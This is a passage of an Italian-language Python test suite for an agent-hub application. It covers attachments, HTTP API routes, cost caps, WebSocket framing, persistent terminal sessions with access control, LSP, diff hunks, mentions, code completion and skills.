        parts = providers._openai_content(self._messages()[0])  # noqa: SLF001
        self.assertEqual([p["type"] for p in parts], ["text", "image_url"])
        self.assertTrue(parts[1]["image_url"]["url"].startswith("data:image/png;base64,"))


class TestAttachmentsInWork(HubCase):
    """Il file allegato arriva davvero al modello, nella forma giusta."""

    def test_an_image_reaches_the_model_as_an_image(self):
        fake = self.install(FakeProvider())
        agent = self.store.add_agent(name="Occhio")
        folder = Path(tempfile.mkdtemp())
        picture = folder / "schermata.png"
        picture.write_bytes(b"\x89PNG\r\n\x1a\n finto ma sufficiente")

        def attach(message_id):
            return [
                self.store.add_attachment(
                    message_id,
                    "schermata.png",
                    "image/png",
                    picture.stat().st_size,
                    str(picture),
                )
            ]

        self.hub.say_to_agent(agent["id"], "che si vede?", attach)
        self.assertTrue(_wait_for(lambda: len(fake.calls) == 1))
        blocks = fake.calls[0]["messages"][-1]["content"]
        immagini = [b for b in blocks if b.get("image")]
        self.assertEqual(len(immagini), 1)
        self.assertEqual(immagini[0]["image"]["mime"], "image/png")
        self.assertTrue(immagini[0]["image"]["data"])

    def test_a_text_file_is_put_in_the_message_not_sent_as_a_picture(self):
        fake = self.install(FakeProvider())
        agent = self.store.add_agent(name="Lettore")

        def attach(message_id):
            return [
                self.store.add_attachment(
                    message_id,
                    "note.txt",
                    "text/plain",
                    20,
                    "",
                    "il capitolato cambia il lunedi",
                )
            ]

        self.hub.say_to_agent(agent["id"], "leggi questo", attach)
        self.assertTrue(_wait_for(lambda: len(fake.calls) == 1))
        testo = said(fake.calls[0]["messages"][-1])
        self.assertIn("il capitolato cambia il lunedi", testo)
        self.assertNotIn("image", str(fake.calls[0]["messages"][-1]["content"]))

    def test_an_attachment_whose_file_vanished_is_declared_not_hidden(self):
        fake = self.install(FakeProvider())
        agent = self.store.add_agent(name="Occhio")

        def attach(message_id):
            return [
                self.store.add_attachment(
                    message_id,
                    "sparita.png",
                    "image/png",
                    10,
                    "/non/ci/sono/sparita.png",
                )
            ]

        self.hub.say_to_agent(agent["id"], "e questa?", attach)
        self.assertTrue(_wait_for(lambda: len(fake.calls) == 1))
        self.assertIn("allegato illeggibile", said(fake.calls[0]["messages"][-1]))

    def test_without_attachments_the_message_keeps_its_old_shape(self):
        fake = self.install(FakeProvider())
        agent = self.store.add_agent(name="Semplice")
        self.hub.say_to_agent(agent["id"], "ciao")
        self.assertTrue(_wait_for(lambda: len(fake.calls) == 1))
        blocks = fake.calls[0]["messages"][-1]["content"]
        self.assertEqual(blocks, [{"text": "ciao", "cache": True}])


class TestEvalHttp(ServerCase):
    """Le rotte dei dataset e dell'annotazione, viste da un browser vero."""

    def test_the_dataset_routes_create_list_and_delete(self):
        _, created = self.call(
            "POST",
            "/api/eval-datasets",
            {"name": "Prova", "tasks": ["a", "b"], "criteria": "chiaro"},
        )
        ds = created["dataset"]
        self.assertEqual(ds["tasks"], ["a", "b"])
        _, listed = self.call("GET", "/api/eval-datasets")
        self.assertTrue(any(d["id"] == ds["id"] for d in listed["datasets"]))
        _, gone = self.call("DELETE", "/api/eval-datasets/" + ds["id"])
        self.assertEqual(gone["deleted"], ds["id"])

    def test_an_empty_dataset_is_refused(self):
        status, _ = self.call("POST", "/api/eval-datasets", {"name": "", "tasks": ["a"]})
        self.assertEqual(status, 400)
        status, _ = self.call("POST", "/api/eval-datasets", {"name": "X", "tasks": []})
        self.assertEqual(status, 400)

    def test_starting_with_an_unknown_dataset_is_refused(self):
        status, _ = self.call(
            "POST", "/api/evaluations", {"agentIds": [], "datasetId": "0123456789ab"}
        )
        self.assertEqual(status, 400)


class TestTracingHttp(ServerCase):
    """Le rotte delle tracce, viste da un browser vero."""

    def test_the_trace_routes_list_and_open(self):
        self.server_module.STORE.add_span(
            trace_id="a1b2c3d4e5f6", span_id="a1b2c3d4e5f6", kind="traccia", name="Dora"
        )
        self.server_module.STORE.add_span(
            trace_id="a1b2c3d4e5f6",
            parent_id="a1b2c3d4e5f6",
            kind="modello",
            name="Dora",
            cost_usd=0.01,
        )
        _, listed = self.call("GET", "/api/traces")
        self.assertTrue(any(t["id"] == "a1b2c3d4e5f6" for t in listed["traces"]))
        _, opened = self.call("GET", "/api/traces/a1b2c3d4e5f6")
        self.assertEqual(len(opened["spans"]), 2)
        status, _ = self.call("GET", "/api/traces/0123456789ab")
        self.assertEqual(status, 404)


class TestMetricsHttp(ServerCase):
    """La rotta delle metriche, col suo riassunto."""

    def test_the_metrics_route_returns_the_shape(self):
        status, body = self.call("GET", "/api/metrics")
        self.assertEqual(status, 200)
        for key in ("summary", "byDay", "byModel", "quality", "errors"):
            self.assertIn(key, body)


class TestKnowledgeRagHttp(ServerCase):
    """La rotta del contesto: i pezzi pertinenti, o tutta la base."""

    def test_the_context_route_returns_the_block_or_everything(self):
        self.server_module.STORE.knowledge.ingest("Guida", "il server ascolta sulla porta 8801")
        _, full = self.call("POST", "/api/knowledge/context", {"full": True})
        self.assertIn("tutti i documenti", full["context"])
        _, block = self.call("POST", "/api/knowledge/context", {"query": "porta del server"})
        self.assertIn("CONOSCENZA", block["context"])


class TestPromptVersioningHttp(ServerCase):
    """Le rotte di versioni, deploy, metriche e playground."""

    def test_versions_deploy_and_metrics_roundtrip(self):
        _, created = self.call("POST", "/api/prompts", {"title": "r", "text": "uno"})
        pid = created["prompt"]["id"]
        _, saved = self.call(
            "POST",
            f"/api/prompts/{pid}/versions",
            {"text": "due", "note": "migliorato"},
        )
        self.assertEqual(saved["version"]["version"], 2)
        _, versions = self.call("GET", f"/api/prompts/{pid}/versions")
        self.assertEqual(len(versions["versions"]), 2)
        _, deployed = self.call("POST", f"/api/prompts/{pid}/deploy", {"version": 1})
        self.assertEqual(deployed["deployed"]["version"], 1)
        _, metrics = self.call("GET", f"/api/prompts/{pid}/metrics")
        self.assertEqual(metrics["metrics"], [])
        self.server_module.STORE.delete_prompt(pid)

    def test_the_playground_runs_a_prompt_and_records_a_run(self):
        agent = self.server_module.STORE.add_agent(
            name="eco", kind="terminal", params={"command": _script(ECHO_SCRIPT)}
        )
        prompt = self.server_module.STORE.add_prompt("p", "testo")
        try:
            _, out = self.call(
                "POST",
                "/api/playground",
                {
                    "agentId": agent["id"],
                    "prompt": "ciao",
                    "promptId": prompt["id"],
                    "version": 1,
                },
            )
            self.assertIn("text", out)
            self.assertEqual(out["run"]["version"], 1)
            _, metrics = self.call("GET", f"/api/prompts/{prompt['id']}/metrics")
            self.assertEqual(metrics["metrics"][0]["runs"], 1)
        finally:
            self.server_module.STORE.delete_prompt(prompt["id"])
            self.server_module.STORE.delete_agent(agent["id"])

    def _paid_playground(self, usage):
        """Il playground su un modello a listino, con il servizio finto."""
        calls = []

        def fake_run(agent, secret, system, messages, on_chunk, *args, **kwargs):
            calls.append(agent["model"])
            on_chunk("ciao")
            return dict(usage)

        body = {"provider": "anthropic", "model": "claude-opus-5", "prompt": "ciao"}
        with (
            mock.patch.object(providers, "probe", return_value=(True, "")),
            mock.patch.object(providers, "run", fake_run),
        ):
            status, out = self.call("POST", "/api/playground", body)
        return status, out, calls

    def test_the_playground_spends_in_the_month(self):
        """S02: il playground passa dalla porta dei costi e la spesa entra nel mese."""
        store = self.server_module.STORE
        before = store.spent_month()
        status, out, calls = self._paid_playground({"tokensIn": 1000, "tokensOut": 1000})
        self.assertEqual(status, 200)
        self.assertEqual(calls, ["claude-opus-5"])
        self.assertAlmostEqual(out["costUsd"], 0.03, places=6)  # 5 + 25 $ per milione
        self.assertAlmostEqual(store.spent_month() - before, 0.03, places=6)

    def test_the_playground_over_the_cap_never_calls_the_model(self):
        store = self.server_module.STORE
        old_cap = store.setting("governor.monthly_cap_eur")
        store.set_setting("governor.monthly_cap_eur", 0)
        try:
            status, out, calls = self._paid_playground({"tokensIn": 1, "tokensOut": 1})
        finally:
            store.set_setting("governor.monthly_cap_eur", old_cap)
        self.assertEqual(status, 402)
        self.assertEqual(calls, [])
        self.assertIn("tetto", out["error"])


class TestProductivityHttp(ServerCase):
    """Chiavi API con scope, etichette ed esportazione."""

    def test_a_read_only_key_can_read_but_not_write(self):
        _, made = self.call("POST", "/api/keys", {"name": "bot", "scopes": ["read"]})
        token = made["key"]["token"]
        status, _ = self.call("POST", "/api/keys", {"name": "altro"}, token=token)
        self.assertEqual(status, 403)
        status, _ = self.call("GET", "/api/keys", token=token)
        self.assertEqual(status, 200)
        self.server_module.STORE.delete_api_key(made["key"]["id"])

    def test_labels_and_export_routes(self):
        _, label = self.call(
            "POST",
            "/api/labels",
            {"resource": "agent:pin", "pinned": True, "tags": ["x"]},
        )
        self.assertTrue(label["label"]["pinned"])
        self.server_module.STORE.add_message("agent:pin", "user", "Operatore", "ciao mondo")
        _, out = self.call("POST", "/api/export", {"format": "csv"})
        self.assertIn("createdAt", out["content"].splitlines()[0])
        self.assertEqual(out["format"], "csv")


class TestExtensibilityHttp(ServerCase):
    """Webhook per i flussi e scoperta OpenAPI."""

    def test_openapi_discovery_route(self):
        _, out = self.call(
            "POST",
            "/api/openapi/discover",
            {"spec": {"paths": {"/ping": {"get": {"operationId": "ping"}}}}},
        )
        self.assertEqual(out["tools"][0]["name"], "ping")

    def test_webhook_trigger_runs_a_workflow_with_input(self):
        agent = self.server_module.STORE.add_agent(
            name="eco", kind="terminal", params={"command": _script(ECHO_SCRIPT)}
        )
        wf = self.server_module.STORE.add_workflow(
            "flusso",
            {
                "nodes": [
                    {
                        "id": "n1",
                        "type": "agent",
                        "agentId": agent["id"],
                        "text": "ripeti {{INPUT}}",
                    }
                ],
                "edges": [],
            },
        )
        _, out = self.call("POST", f"/api/workflows/{wf['id']}/trigger", {"text": "ciao"})
        self.assertIn("runId", out)
        self.server_module.STORE.delete_workflow(wf["id"])
        self.server_module.STORE.delete_agent(agent["id"])


# ------------------------------------------------------------------ terminale


class TestWebSocketFraming(unittest.TestCase):
    """Il protocollo WebSocket, ridotto a funzioni pure."""

    def test_the_accept_key_matches_the_rfc_vector(self):
        self.assertEqual(ws.accept_key("dGhlIHNhbXBsZSBub25jZQ=="), "s3pPLMBiTxaQ9kYGzzhZRbK+xOo=")

    def test_a_frame_roundtrips_through_the_decoder(self):
        for opcode, payload in ((ws.OP_TEXT, b"ciao"), (ws.OP_BINARY, b"\x00\x01\xff")):
            decoder = ws.FrameDecoder()
            decoder.feed(ws.encode_frame(opcode, payload))
            self.assertEqual(decoder.next(), (opcode, payload))
            self.assertIsNone(decoder.next())

    def test_large_frames_cross_the_length_thresholds(self):
        for size in (126, 65536, 70000):
            payload = b"x" * size
            decoder = ws.FrameDecoder()
            decoder.feed(ws.encode_frame(ws.OP_BINARY, payload))
            self.assertEqual(decoder.next(), (ws.OP_BINARY, payload))

    def test_a_masked_client_frame_is_unmasked(self):
        payload = b"abc"
        mask = b"\x01\x02\x03\x04"
        masked = bytes(b ^ mask[i % 4] for i, b in enumerate(payload))
        frame = bytes([0x82, 0x80 | len(payload)]) + mask + masked
        decoder = ws.FrameDecoder()
        decoder.feed(frame)
        self.assertEqual(decoder.next(), (ws.OP_BINARY, payload))

    def test_a_fragmented_message_is_reassembled(self):
        decoder = ws.FrameDecoder()
        decoder.feed(bytes([0x01, 0x03]) + b"hel")  # testo, fin=0
        self.assertIsNone(decoder.next())
        decoder.feed(bytes([0x80, 0x02]) + b"lo")  # continuazione, fin=1
        self.assertEqual(decoder.next(), (ws.OP_TEXT, b"hello"))

    def test_a_ping_is_reported_and_a_pong_is_ignored(self):
        decoder = ws.FrameDecoder()
        decoder.feed(bytes([0x89, 0x00]))
        self.assertEqual(decoder.next(), (ws.OP_PING, b""))
        decoder.feed(bytes([0x8A, 0x01]) + b"x")
        self.assertIsNone(decoder.next())

    def test_a_partial_frame_waits_for_the_rest(self):
        decoder = ws.FrameDecoder()
        frame = ws.encode_frame(ws.OP_TEXT, b"lungo")
        decoder.feed(frame[:3])
        self.assertIsNone(decoder.next())
        decoder.feed(frame[3:])
        self.assertEqual(decoder.next(), (ws.OP_TEXT, b"lungo"))


class _FakeBackend:
    """Un terminale di cartone: echeggia l'input e registra tutto il resto."""

    def __init__(self):
        self.sent = bytearray()
        self.chunks = []
        self.resized = []
        self.closed = False

    def write(self, data):
        self.sent += data
        self.chunks.append(bytes(data))

    def read(self, size=4096):
        return self.chunks.pop(0) if self.chunks else b""

    def resize(self, cols, rows):
        self.resized.append((cols, rows))

    def alive(self):
        return True

    def close(self):
        self.closed = True


class TestTerminal(unittest.TestCase):
    """Il terminale dietro un finto backend e dietro un processo vero."""

    def test_it_runs_a_real_process_and_keeps_its_output(self):
        term = terminal.Terminal(command=[sys.executable, "-u", "-c", "print('ciao')"])
        collected = bytearray()

        def drained():
            nonlocal collected
            collected += term.read_available()
            return b"ciao" in collected or not term.alive()

        self.assertTrue(_wait_for(drained), bytes(collected))
        self.assertIn(b"ciao", bytes(collected))
        term.close()

    def test_write_read_run_and_close_through_a_fake_backend(self):
        fake = _FakeBackend()
        with mock.patch.object(terminal, "_start_backend", return_value=fake):
            term = terminal.Terminal()
        term.resize(120, 40)
        self.assertEqual(fake.resized, [(120, 40)])
        result = term.run("ciao", settle=0.05)
        self.assertIn("ciao", result["output"])
        self.assertIn(b"ciao\n", fake.sent)
        self.assertTrue(term.alive())
        term.close()
        self.assertTrue(fake.closed)


class _WsClient:
    """Il client WebSocket minimale dei test: socket grezzo, frame mascherati."""

    def __init__(self, port: int, path: str):
        self.sock = socket.create_connection(("127.0.0.1", port), timeout=10)
        request = (
            f"GET {path} HTTP/1.1\r\nHost: 127.0.0.1:{port}\r\n"
            "Upgrade: websocket\r\nConnection: Upgrade\r\n"
            "Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==\r\n"
            "Sec-WebSocket-Version: 13\r\n\r\n"
        )
        self.sock.sendall(request.encode("ascii"))
        head = b""
        while b"\r\n\r\n" not in head:
            chunk = self.sock.recv(1)
            if not chunk:
                break
            head += chunk
        self.head = head.decode("latin-1")
        self.status = int(self.head.split(" ", 2)[1]) if self.head else 0
        self.decoder = ws.FrameDecoder()
        self.frames: list[tuple[int, bytes]] = []

    def send(self, opcode: int, payload: bytes = b"") -> None:
        mask = b"\x0a\x0b\x0c\x0d"
        masked = bytes(b ^ mask[i % 4] for i, b in enumerate(payload))
        assert len(payload) < 126
        self.sock.sendall(bytes([0x80 | opcode, 0x80 | len(payload)]) + mask + masked)

    def pull(self, seconds: float = 0.3) -> None:
        self.sock.settimeout(seconds)
        try:
            data = self.sock.recv(65536)
        except (TimeoutError, OSError):
            return
        if data:
            self.decoder.feed(data)
        while (frame := self.decoder.next()) is not None:
            self.frames.append(frame)

    def wait_binary(self, needle: bytes, seconds: float = 10.0) -> bool:
        deadline = time.time() + seconds
        while time.time() < deadline:
            if needle in b"".join(p for op, p in self.frames if op == ws.OP_BINARY):
                return True
            self.pull()
        return False

    def wait_text(self, kind: str, seconds: float = 10.0) -> dict | None:
        deadline = time.time() + seconds
        while time.time() < deadline:
            for op, payload in self.frames:
                if op == ws.OP_TEXT:
                    try:
                        message = json.loads(payload.decode("utf-8"))
                    except ValueError:
                        continue
                    if message.get("type") == kind:
                        return message
            self.pull()
        return None

    def binary(self) -> bytes:
        return b"".join(p for op, p in self.frames if op == ws.OP_BINARY)

    def close(self) -> None:
        with contextlib.suppress(OSError):
            self.sock.shutdown(socket.SHUT_RDWR)
        with contextlib.suppress(OSError):
            self.sock.close()


class TestTerminalWebSocketSessions(ServerCase):
    """`/terminal?session=<id>` si aggancia alle sessioni persistenti (T-101b)."""

    def setUp(self):
        self.server_module._ensure_admin()
        self.cwd = tempfile.mkdtemp()
        status, body = self.call(
            "POST", "/api/terminal-sessions", {"profile": "default", "cwd": self.cwd}
        )
        self.assertEqual(status, 200, body)
        self.sid = body["id"]
        self.clients: list[_WsClient] = []

    def tearDown(self):
        for client in self.clients:
            client.close()
        self.call("DELETE", f"/api/terminal-sessions/{self.sid}")

    def open(self, session=None, cursor=None, token=None, extra=""):
        token = self.server_module.TOKEN if token is None else token
        path = f"/terminal?token={token}{extra}"
        if session is not None:
            path += f"&session={session}"
        if cursor is not None:
            path += f"&cursor={cursor}"
        client = _WsClient(self.port, path)
        self.clients.append(client)
        return client

    def session(self):
        return self.server_module.TERMINAL_SESSIONS.get(self.sid)

    def test_attach_replays_the_transcript_then_streams_and_takes_input(self):
        self.session().write(b"echo primoMARK\n")
        self.assertTrue(_wait_for(lambda: "primoMARK" in self.session().transcript))
        client = self.open(self.sid)
        self.assertEqual(client.status, 101)
        info = client.wait_text("attached")
        self.assertIsNotNone(info)
        self.assertGreater(info["replayed"], 0)
        self.assertTrue(client.wait_binary(b"primoMARK"))
        client.send(ws.OP_BINARY, b"echo secondoMARK\n")
        self.assertTrue(client.wait_binary(b"secondoMARK"))

    def test_cursor_skips_what_the_client_already_has(self):
        self.session().write(b"echo vecchioMARK\n")
        self.assertTrue(_wait_for(lambda: "vecchioMARK" in self.session().transcript))
        time.sleep(0.4)
        cursor = self.session().reconnect_cursor
        client = self.open(self.sid, cursor=cursor)
        info = client.wait_text("attached")
        assert info is not None
        # al piu' un prompt sopraggiunto
        self.assertLessEqual(info["replayed"], 5)
        client.send(ws.OP_BINARY, b"echo nuovoMARK\n")
        self.assertTrue(client.wait_binary(b"nuovoMARK"))
        self.assertNotIn(b"vecchioMARK", client.binary())

    def test_resize_reaches_the_session(self):
        client = self.open(self.sid)
        client.wait_text("attached")
        client.send(ws.OP_TEXT, b'{"type":"resize","cols":101,"rows":33}')
        term = self.session()._term
        self.assertTrue(_wait_for(lambda: (term.cols, term.rows) == (101, 33)))

    def test_closing_the_websocket_keeps_the_session_and_it_can_be_reattached(self):
        client = self.open(self.sid)
        client.wait_text("attached")
        client.send(ws.OP_BINARY, b"echo restoMARK\n")
        self.assertTrue(client.wait_binary(b"restoMARK"))
        client.send(ws.OP_CLOSE)
        client.close()
        time.sleep(0.4)
        status, body = self.call("GET", "/api/terminal-sessions")
        listed = {entry["id"]: entry for entry in body["sessions"]}
        self.assertTrue(listed[self.sid]["alive"])
        # L'output prodotto a pannello staccato finisce comunque nel
        # trascritto.
        self.session().write(b"echo mentreAssenteMARK\n")
        self.assertTrue(_wait_for(lambda: "mentreAssenteMARK" in self.session().transcript))
        again = self.open(self.sid)
        again.wait_text("attached")
        self.assertTrue(again.wait_binary(b"restoMARK"))
        self.assertTrue(again.wait_binary(b"mentreAssenteMARK"))

    def test_two_websockets_on_the_same_session_both_get_the_output(self):
        first = self.open(self.sid)
        second = self.open(self.sid)
        first.wait_text("attached")
        second.wait_text("attached")
        first.send(ws.OP_BINARY, b"echo dueMARK\n")
        self.assertTrue(first.wait_binary(b"dueMARK"))
        self.assertTrue(second.wait_binary(b"dueMARK"))

    def test_an_unknown_session_gets_a_json_error_and_a_clean_close(self):
        client = self.open("0123456789abcdef")
        self.assertEqual(client.status, 101)
        error = client.wait_text("error")
        self.assertIsNotNone(error)
        self.assertIn("sconosciuta", error["message"])
        deadline = time.time() + 5
        while time.time() < deadline and not any(op == ws.OP_CLOSE for op, _ in client.frames):
            client.pull()
        self.assertTrue(any(op == ws.OP_CLOSE for op, _ in client.frames))

    def test_without_a_session_the_old_behaviour_is_unchanged(self):
        before = len(self.server_module.TERMINAL_SESSIONS.list_sessions())
        client = self.open()
        self.assertEqual(client.status, 101)
        client.send(ws.OP_BINARY, b"echo compatMARK\n")
        self.assertTrue(client.wait_binary(b"compatMARK"))
        self.assertEqual(len(self.server_module.TERMINAL_SESSIONS.list_sessions()), before)

    def test_a_wrong_token_is_refused_before_any_upgrade(self):
        client = self.open(self.sid, token="sbagliato")
        self.assertEqual(client.status, 403)

    def test_a_finished_process_is_reported_as_exit(self):
        client = self.open(self.sid)
        client.wait_text("attached")
        client.send(ws.OP_BINARY, b"exit\n")
        self.assertIsNotNone(client.wait_text("exit"))
        status, body = self.call("GET", "/api/terminal-sessions")
        listed = {entry["id"]: entry for entry in body["sessions"]}
        self.assertFalse(listed[self.sid]["alive"])
        late = self.open(self.sid)
        self.assertIsNotNone(late.wait_text("exit"))

    def test_a_missing_cwd_is_a_readable_400(self):
        status, body = self.call(
            "POST",
            "/api/terminal-sessions",
            {"profile": "default", "cwd": self.cwd + "/nonesiste"},
        )
        self.assertEqual(status, 400)
        self.assertIn("non esiste", body["error"])

    def test_the_list_declares_the_profiles(self):
        status, body = self.call("GET", "/api/terminal-sessions")
        self.assertEqual(status, 200)
        self.assertIn("default", [entry["id"] for entry in body["profiles"]])

    def test_an_operator_cannot_use_the_terminal_routes(self):
        self.call(
            "POST",
            "/api/users",
            {"username": "op_term", "password": "pw", "role": "operator"},
        )
        _, login = self.call(
            "POST", "/api/login", {"username": "op_term", "password": "pw"}, token=False
        )
        operator = login["token"]
        self.assertEqual(self.call("GET", "/api/terminal-sessions", token=operator)[0], 403)
        self.assertEqual(
            self.call("POST", "/api/terminal-sessions", {"profile": "default"}, token=operator)[0],
            403,
        )
        self.assertEqual(
            self.call("DELETE", f"/api/terminal-sessions/{self.sid}", token=operator)[0],
            403,
        )


# ------------------------------------------------------------ linguaggio


class TestLsp(unittest.TestCase):
    """Il client LSP: framing del protocollo e, se installato, risposte vere."""

    def test_a_message_is_read_out_of_the_frame(self):
        stream = io.BytesIO(b'Content-Length: 18\r\n\r\n{"jsonrpc":"2.0"}')
        self.assertEqual(lsp._read_message(stream)["jsonrpc"], "2.0")
        self.assertIsNone(lsp._read_message(io.BytesIO(b"")))

    def test_installed_is_a_boolean(self):
        self.assertIsInstance(lsp.installed(), bool)

    @unittest.skipUnless(lsp.installed(), "jedi-language-server non installato")
    def test_hover_definition_and_diagnostics_on_a_real_file(self):
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            (root / "mod.py").write_text(
                'def saluto():\n    """Un saluto."""\n    return \'ciao\'\n\nsaluto()\n',
                encoding="utf-8",
            )
            (root / "rotto.py").write_text("def f(:\n    pass\n", encoding="utf-8")
            client = lsp.LspClient()
            try:
                client.open(root, "mod.py", (root / "mod.py").read_text(encoding="utf-8"))
                self.assertTrue(client.available)
                hover = client.hover(root, "mod.py", 0, 4)
                self.assertIsNotNone(hover)
                self.assertIn("saluto", hover["text"])
                definition = client.definition(root, "mod.py", 4, 0)
                self.assertIsNotNone(definition)
                self.assertEqual(definition["path"], "mod.py")
                diags = client.open(
                    root, "rotto.py", (root / "rotto.py").read_text(encoding="utf-8")
                )
                self.assertTrue(any(d["severity"] == 1 for d in diags))
            finally:
                client.close()


# -------------------------------------------------- hunk (diff per-hunk)


class TestSelfeditHunks(unittest.TestCase):
    """Un diff unificato ridotto a hunk, applicati uno alla volta."""

    def test_a_diff_is_split_into_hunks(self):
        diff = (
            "--- a.py\n+++ a.py (proposto)\n"
            "@@ -1,3 +1,3 @@\n def f():\n-    return 1\n+    return 2\n"
            "@@ -10,2 +10,2 @@\n-    y = 9\n+    y = 10\n"
        )
        hunks = selfedit.parse_hunks(diff)
        self.assertEqual(len(hunks), 2)
        self.assertEqual(hunks[0]["oldStart"], 1)
        self.assertEqual(hunks[1]["oldStart"], 10)
        self.assertEqual([entry["kind"] for entry in hunks[0]["lines"]], ["context", "del", "add"])

    def test_selected_hunks_are_applied_only_those(self):
        text = "def f():\n    return 1\n\n\ndef g():\n    return 9\n"
        diff = (
            "--- a.py\n+++ a.py (proposto)\n"
            "@@ -1,3 +1,3 @@\n def f():\n-    return 1\n+    return 2\n"
            "@@ -5,3 +5,3 @@\n def g():\n-    return 9\n+    return 10\n"
        )
        hunks = selfedit.parse_hunks(diff)
        updated = selfedit.Editor.apply_selected(text, [hunks[0]])
        self.assertIn("return 2", updated)
        self.assertIn("return 9", updated)  # il secondo hunk e' rimasto
        self.assertNotIn("return 10", updated)

    def test_a_stale_hunk_is_refused(self):
        text = "def f():\n    return 3\n"
        diff = (
            "--- a.py\n+++ a.py (proposto)\n"
            "@@ -1,3 +1,3 @@\n def f():\n-    return 1\n+    return 2\n"
        )
        hunks = selfedit.parse_hunks(diff)
        with self.assertRaises(selfedit.EditError):
            selfedit.Editor.apply_selected(text, hunks)


# -------------------------------------------------- mention (@-file/simbolo)


class TestMentions(unittest.TestCase):
    """I @-mentions di file e simboli si sciolgono in contesto per l'agente."""

    def setUp(self):
        self.root = Path(tempfile.mkdtemp())
        self.index = code_index.CodeIndex()

    def test_file_mentions_resolve_to_content(self):
        (self.root / "note.txt").write_text("prima riga\nseconda riga\n", encoding="utf-8")
        context = mentions.resolve("@file:note.txt", self.root, self.index)
        self.assertIn("FILE note.txt", context)
        self.assertIn("seconda riga", context)

    def test_symbol_mentions_resolve_to_definitions(self):
        self.index.index_file("lib.py", "def saluta(nome):\n    return 'ciao'\n")
        context = mentions.resolve("@symbol:saluta", self.root, self.index)
        self.assertIn("SIMBOLO saluta", context)
        self.assertIn("saluta", context)

    def test_a_missing_file_is_reported_not_ignored(self):
        context = mentions.resolve("@file:assente.txt", self.root, self.index)
        self.assertIn("non leggibile", context)

    def test_candidates_find_files_and_symbols(self):
        (self.root / "app").mkdir()
        (self.root / "app" / "main.py").write_text("x = 1\n", encoding="utf-8")
        self.index.index_file("app/main.py", "def avvia():\n    pass\n")
        by_symbol = mentions.candidates("avvia", self.root, self.index)
        self.assertTrue(any(s["name"] == "avvia" for s in by_symbol["symbols"]))
        by_file = mentions.candidates("main", self.root, self.index)
        self.assertTrue(any("main.py" in f["path"] for f in by_file["files"]))


# -------------------------------------------------- regole per-percorso


class TestPerPathRules(unittest.TestCase):
    """Le regole scritte in una cartella valgono solo per quella cartella."""

    def setUp(self):
        self.root = Path(tempfile.mkdtemp())

    def test_paths_are_extracted_from_a_message(self):
        paths = rules.paths_in("modifica @file:ryzhuk_os/hub.py e ryzhuk_os/server.py")
        self.assertIn("ryzhuk_os/hub.py", paths)
        self.assertIn("ryzhuk_os/server.py", paths)

    def test_rules_of_the_cited_directory_are_collected(self):
        (self.root / "ryzhuk_os").mkdir()
        (self.root / "ryzhuk_os" / "regole.md").write_text(
            "regola di ryzhuk_os\n", encoding="utf-8"
        )
        out = rules.path_rules("@file:ryzhuk_os/hub.py", self.root)
        self.assertIn("REGOLE PER ryzhuk_os", out)
        self.assertIn("regola di ryzhuk_os", out)

    def test_rules_are_scoped_to_their_own_directory(self):
        (self.root / "a").mkdir()
        (self.root / "b").mkdir()
        (self.root / "a" / "regole.md").write_text("regola di a\n", encoding="utf-8")
        (self.root / "b" / "regole.md").write_text("regola di b\n", encoding="utf-8")
        out = rules.path_rules("@file:a/uno.py", self.root)
        self.assertIn("regola di a", out)
        self.assertNotIn("regola di b", out)

    def test_ancestor_rules_reach_subdirectories(self):
        (self.root / "regole.md").write_text("regola globale\n", encoding="utf-8")
        (self.root / "sub").mkdir()
        out = rules.path_rules("@file:sub/uno.py", self.root)
        self.assertIn("REGOLE PER progetto", out)
        self.assertIn("regola globale", out)


# -------------------------------------------------- completamento codice


class TestCompletion(unittest.TestCase):
    """Il trigramma completa il codice, il FIM e' un di piu' che non blocca."""

    def setUp(self):
        self.root = Path(tempfile.mkdtemp())

    def test_a_trigram_suggests_the_most_likely_next_token(self):
        model = completion.Trigram()
        model.feed("with open(percorso) as f:\n    return f.read()\n")
        self.assertIn("percorso", model.suggest("with open("))

    def test_local_suggestions_read_the_project_corpus(self):
        (self.root / "lib.py").write_text(
            "def apri_file(percorso):\n    with open(percorso) as f:\n        return f.read()\n",
            encoding="utf-8",
        )
        suggestions = completion.local_suggestions(self.root, "with open(", len("with open("))
        self.assertIn("percorso", suggestions)

    def test_complete_falls_back_to_local_without_credentials(self):
        store = _temp_store()
        (self.root / "lib.py").write_text(
            "def saluta(nome):\n    return 'ciao'\n", encoding="utf-8"
        )
        with mock.patch.object(completion, "_fim_credential", return_value=None):
            out = completion.complete(store, self.root, "def saluta(", len("def saluta("))
        self.assertIn("nome", out)

    def test_complete_prefers_fim_when_a_key_exists(self):
        store = _temp_store()
        store.add_credential("deepseek", "chiave", "sk-segretissimo")
        with mock.patch.object(completion, "fim_suggestions", return_value="return None\n"):
            out = completion.complete(store, self.root, "def f():\n    ", 10)
        self.assertEqual(out, ["return None\n"])


# -------------------------------------------------- shell desktop (Qt)


class TestDesktopShell(unittest.TestCase):
    """La shell desktop e' un di piu': si importa senza PySide6 e dice cosa manca."""

    def test_a_closed_port_is_reported_down(self):
        self.assertFalse(shell.is_up("http://127.0.0.1:1", timeout=0.3))

    def test_the_missing_pyside_hint_tells_what_to_install(self):
        self.assertIn("PySide6", shell._missing())

    def test_the_shell_points_at_the_default_server(self):
        self.assertEqual(shell.DEFAULT_URL, "http://127.0.0.1:8801")


# ------------------------------------------------------------- skill


class TestSkills(unittest.TestCase):
    """Le procedure riusabili: parsing, elenco, scelta per rilevanza."""

    def setUp(self):
        self.root = Path(tempfile.mkdtemp())

    def test_a_skill_is_parsed_from_its_markdown(self):
        skill = skills.parse_skill(
            "---\nname: deploy\ndescription: come deployare\n---\n\nfai cosi\n"
        )
        self.assertEqual(skill["name"], "deploy")
        self.assertEqual(skill["body"], "fai cosi")

    def test_listing_brief_and_relevant_context(self):
        skills.save_skill("deploy", "come fare il deploy", "passi per deployare", self.root)
        skills.save_skill("ricette", "ricette di cucina", "impasta e cuoci", self.root)
        self.assertEqual([s["name"] for s in skills.list_skills(self.root)], ["deploy", "ricette"])
        self.assertIn("deploy", skills.brief(self.root))
        ctx = skills.context_for("come deployare il progetto", root=self.root)
        self.assertIn("deploy", ctx)
        self.assertNotIn("ricette", ctx)

    def test_a_skill_is_deleted(self):
        skills.save_skill("x", "desc", "corpo", self.root)
        self.assertTrue(skills.delete_skill("x", self.root))
        self.assertFalse(skills.delete_skill("x", self.root))
        self.assertEqual(skills.list_skills(self.root), [])

    def test_the_capability_is_declared_on_by_default(self):
